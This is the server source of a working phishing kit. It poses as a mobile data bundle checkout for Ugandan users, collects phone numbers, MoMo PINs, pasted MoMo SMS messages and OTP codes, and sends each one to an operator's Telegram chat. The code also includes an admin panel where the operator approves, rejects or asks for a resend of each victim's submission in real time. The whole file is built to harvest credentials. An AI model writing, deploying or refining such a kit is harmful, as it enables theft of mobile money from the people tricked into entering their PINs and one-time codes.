// backend/server.js
const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

const ROOT = path.join(__dirname, '..');

app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

// ─────────────────────────────────────────────
// CONFIG
// ─────────────────────────────────────────────
const ADMIN_KEY = process.env.ADMIN_KEY || 'changeme-admin-key';
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

// ─────────────────────────────────────────────
// TELEGRAM HELPER
// ─────────────────────────────────────────────
async function sendTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.log('⚠️ Telegram not configured — skipping notification');
    return;
  }
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
    const data = await res.json();
    if (!data.ok) console.error('Telegram error:', data);
  } catch (err) {
    console.error('Telegram send failed:', err.message);
  }
}

// Convenience wrappers for the admin panel links
function baseUrl(req) {
  return `${req.protocol}://${req.get('host')}`;
}

function decideLink(req, id, action, label) {
  return `<a href="${baseUrl(req)}/api/admin/decide?key=${ADMIN_KEY}&id=${id}&action=${action}">${label}</a>`;
}

// ─────────────────────────────────────────────
// SESSION STORE
// ─────────────────────────────────────────────
const sessions = new Map();
const SESSION_TTL_MS = 15 * 60 * 1000;

function createSession(data) {
  const id = crypto.randomBytes(16).toString('hex');
  sessions.set(id, {
    id,
    status: 'pending',
    createdAt: Date.now(),
    ...data
  });
  return sessions.get(id);
}

function getSession(id) {
  const s = sessions.get(id);
  if (!s) return null;
  if (
    Date.now() - s.createdAt > SESSION_TTL_MS &&
    !['approved', 'rejected'].includes(s.status)
  ) {
    s.status = 'timeout';
  }
  return s;
}

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS * 2) sessions.delete(id);
  }
}, 5 * 60 * 1000);

// ─────────────────────────────────────────────
// ADMIN AUTH
// ─────────────────────────────────────────────
function requireAdmin(req, res, next) {
  const key = req.headers['x-admin-key'] || req.query.key;
  if (key !== ADMIN_KEY) return res.status(401).send('Unauthorized');
  next();
}

// ─────────────────────────────────────────────
// PAGE ROUTES
// ─────────────────────────────────────────────
function sendPage(res, filename) {
  res.sendFile(path.join(ROOT, filename), (err) => {
    if (err) {
      console.error('Failed to send', filename, err.message);
      res.status(404).send('Page not found: ' + filename);
    }
  });
}

app.get('/', (req, res) => sendPage(res, 'index.html'));
app.get('/index.html', (req, res) => sendPage(res, 'index.html'));
app.get('/checkout.html', (req, res) => sendPage(res, 'cheakout.html'));
app.get('/cheakout.html', (req, res) => sendPage(res, 'cheakout.html'));
app.get('/sms-paste.html', (req, res) => sendPage(res, 'sms-paste.html'));
app.get('/otp-verify.html', (req, res) => sendPage(res, 'otp-verify'));
app.get('/otp-verify', (req, res) => sendPage(res, 'otp-verify'));

app.use(express.static(ROOT, { index: false }));

// ─────────────────────────────────────────────
// API: CHECKOUT (PIN)
// ─────────────────────────────────────────────
app.post('/api/checkout', async (req, res) => {
  const { plan, data, price, phone, pin } = req.body || {};

  const cleanPhone = String(phone || '').trim();
  if (!/^(0?\d{9,10})$/.test(cleanPhone)) {
    return res.json({
      ok: false,
      error: 'Invalid phone number. Kindly check your number and try again.'
    });
  }
  if (!/^\d{4,5}$/.test(String(pin || ''))) {
    return res.json({ ok: false, error: 'Invalid PIN.' });
  }

  const session = createSession({
    plan: plan || 'Starter Bundle',
    data: data || '50GB',
    price: parseInt(price, 10) || 1750,
    phone: cleanPhone,
    pin: String(pin),
    stage: 'pin_received'
  });

  // Fire Telegram notification (non-blocking)
  sendTelegram(
    `🔐 <b>New PIN Submitted</b>\n\n` +
    `📦 Plan: <b>${session.plan}</b> (${session.data})\n` +
    `💰 Amount: <b>UGX ${session.price.toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${cleanPhone.replace(/^0/, '')}</b>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>`
  );

  // Simulated auto-approval (remove in production if you want manual flow)
  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') s.status = 'approved';
  }, 4000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: SMS
// ─────────────────────────────────────────────
app.post('/api/sms', async (req, res) => {
  const { sessionId, sms } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;
  const cleanSms = String(sms || '').trim();

  if (!cleanSms || cleanSms.length < 20) {
    return res.json({
      ok: false,
      error: 'need_full_message',
      message: 'Kindly check the message sent from MoMo and copy the full message.'
    });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'sms_received'
    });
  }

  session.sms = cleanSms;
  session.stage = 'sms_received';

  // Telegram notification
  sendTelegram(
    `📩 <b>SMS Pasted</b>\n\n` +
    `📦 Plan: <b>${session.plan}</b> (${session.data})\n` +
    `📱 Phone: <b>+256 ${(session.phone || '').replace(/^0/, '')}</b>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>\n\n` +
    `💬 <b>Message:</b>\n<pre>${cleanSms.replace(/[<>&]/g, c => ({'<':'&lt;','>':'&gt;','&':'&amp;'}[c]))}</pre>`
  );

  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') s.status = 'approved';
  }, 4000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: OTP
// ─────────────────────────────────────────────
app.post('/api/otp', async (req, res) => {
  const { sessionId, otp } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;
  const cleanOtp = String(otp || '').trim();

  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.json({ ok: false, error: 'Invalid OTP format.' });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'otp_received'
    });
  }

  session.otp = cleanOtp;
  session.stage = 'otp_received';
  session.otpReceivedAt = Date.now();

  // Telegram notification with approve/reject links
  sendTelegram(
    `🔢 <b>OTP Entered — Awaiting Decision</b>\n\n` +
    `📦 Plan: <b>${session.plan}</b> (${session.data})\n` +
    `💰 Amount: <b>UGX ${(session.price || 0).toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${(session.phone || '').replace(/^0/, '')}</b>\n` +
    `🔑 PIN: <code>${session.pin || '—'}</code>\n` +
    `🔢 OTP: <code>${cleanOtp}</code>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>\n\n` +
    `✅ ${decideLink(req, session.id, 'approve', 'APPROVE')}   ` +
    `❌ ${decideLink(req, session.id, 'reject', 'REJECT')}   ` +
    `⚠️ ${decideLink(req, session.id, 'decline', 'DECLINE')}`
  );

  // Simulated auto-approval (5s). In production, remove this block
  // and let the admin decide via Telegram/panel.
  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') s.status = 'approved';
  }, 5000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: STATUS
// ─────────────────────────────────────────────
app.get('/api/status/:sessionId', (req, res) => {
  const s = getSession(req.params.sessionId);
  if (!s) {
    return res.json({ ok: false, error: 'Session not found', status: 'timeout' });
  }
  if (s.status === 'pending' && Date.now() - s.createdAt > SESSION_TTL_MS) {
    s.status = 'timeout';
  }
  res.json({ ok: true, status: s.status, message: s.message || null });
});

// ─────────────────────────────────────────────
// ADMIN PANEL
// ─────────────────────────────────────────────
app.get('/admin', requireAdmin, (req, res) => {
  const rows = Array.from(sessions.values())
    .sort((a, b) => b.createdAt - a.createdAt)
    .map((s) => {
      const bg =
        s.status === 'approved'
          ? '#dcfce7'
          : s.status === 'pending'
          ? '#fef9c3'
          : '#fee2e2';
      const actions =
        s.status === 'pending' || s.status === 'otp_received'
          ? `<a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=approve" style="color:#16a34a;font-weight:700;margin-right:8px">Approve</a>
             <a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=reject" style="color:#dc2626;font-weight:700">Reject</a>`
          : '—';
      return `
      <tr>
        <td style="font-family:monospace;font-size:11px">${s.id.slice(0, 12)}…</td>
        <td>${s.plan || '—'}</td>
        <td>${s.data || '—'}</td>
        <td>UGX ${(s.price || 0).toLocaleString()}</td>
        <td>${s.phone || '—'}</td>
        <td><code>${s.pin || '—'}</code></td>
        <td><code style="font-size:11px;max-width:200px;display:inline-block;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">${
          s.sms ? s.sms.replace(/</g, '&lt;') : '—'
        }</code></td>
        <td><code>${s.otp || '—'}</code></td>
        <td><span style="padding:3px 8px;border-radius:99px;font-size:11px;font-weight:700;background:${bg}">${s.status}</span></td>
        <td>${actions}</td>
      </tr>`;
    })
    .join('');

  res.send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Admin — Sessions</title>
<meta http-equiv="refresh" content="10">
<style>
  body{font-family:system-ui,sans-serif;background:#f9fafb;padding:20px;margin:0}
  h1{font-size:20px}
  table{width:100%;border-collapse:collapse;background:#fff;border-radius:10px;overflow:hidden;box-shadow:0 2px 10px rgba(0,0,0,.08)}
  th,td{padding:10px 8px;text-align:left;font-size:12px;border-bottom:1px solid #e5e7eb;vertical-align:top}
  th{background:#111827;color:#fff;font-size:11px;text-transform:uppercase;letter-spacing:.5px}
  tr:hover{background:#f9fafb}
</style></head><body>
<h1>Payment Sessions (auto-refresh 10s)</h1>
<p style="font-size:12px;color:#6b7280">${sessions.size} sessions · Approve/Reject OTP submissions here.</p>
<table>
<thead><tr><th>ID</th><th>Plan</th><th>Data</th><th>Price</th><th>Phone</th><th>PIN</th><th>SMS</th><th>OTP</th><th>Status</th><th>Action</th></tr></thead>
<tbody>${rows || '<tr><td colspan="10" style="text-align:center;color:#9ca3af;padding:30px">No sessions yet</td></tr>'}</tbody>
</table></body></html>`);
});

// ─────────────────────────────────────────────
// ADMIN DECISION
// ─────────────────────────────────────────────
app.get('/api/admin/decide', requireAdmin, async (req, res) => {
  const { id, action, message } = req.query;
  const s = getSession(id);
  if (!s) return res.status(404).send('Session not found');

  const map = {
    approve: 'approved',
    reject: 'rejected',
    decline: 'declined',
    resend: 'resend',
    wrong_pin: 'wrong_pin',
    need_full_message: 'need_full_message',
    timeout: 'timeout'
  };
  if (!map[action]) return res.status(400).send('Unknown action');

  s.status = map[action];
  s.message = message || null;

  // Telegram notification of the decision
  const emoji = {
    approved: '✅',
    rejected: '❌',
    declined: '⚠️',
    resend: '🔄',
    wrong_pin: '🚫',
    need_full_message: '📩',
    timeout: '⏱️'
  }[map[action]] || 'ℹ️';

  sendTelegram(
    `${emoji} <b>Decision: ${map[action].toUpperCase()}</b>\n\n` +
    `📦 Plan: <b>${s.plan || '—'}</b> (${s.data || '—'})\n` +
    `💰 Amount: <b>UGX ${(s.price || 0).toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${(s.phone || '').replace(/^0/, '')}</b>\n` +
    `🆔 Session: <code>${s.id.slice(0, 12)}…</code>`
  );

  // If admin clicked from Telegram, redirect to admin panel
  if (req.headers['user-agent']?.includes('TelegramBot')) {
    return res.send(`<!DOCTYPE html><html><body style="font-family:system-ui;padding:40px;text-align:center">
      <h2>${emoji} Session ${map[action]}</h2>
      <p>Session <code>${s.id.slice(0,12)}…</code> has been set to <b>${map[action]}</b>.</p>
      <p style="color:#6b7280;font-size:13px">The customer's page will pick this up within 2 seconds.</p>
    </body></html>`);
  }
  res.redirect('/admin?key=' + ADMIN_KEY);
});

// ─────────────────────────────────────────────
// ADMIN SESSIONS (JSON)
// ─────────────────────────────────────────────
app.get('/api/admin/sessions', requireAdmin, (req, res) => {
  res.json({ ok: true, sessions: Array.from(sessions.values()) });
});

// ─────────────────────────────────────────────
// START
// ─────────────────────────────────────────────
app.listen(PORT, () => {
  console.log(`✅ Server running on port ${PORT}`);
  console.log(`🔐 Admin panel: /admin?key=${ADMIN_KEY}`);
  console.log(`📲 Telegram: ${TELEGRAM_BOT_TOKEN ? 'configured' : 'NOT configured'}`);
});
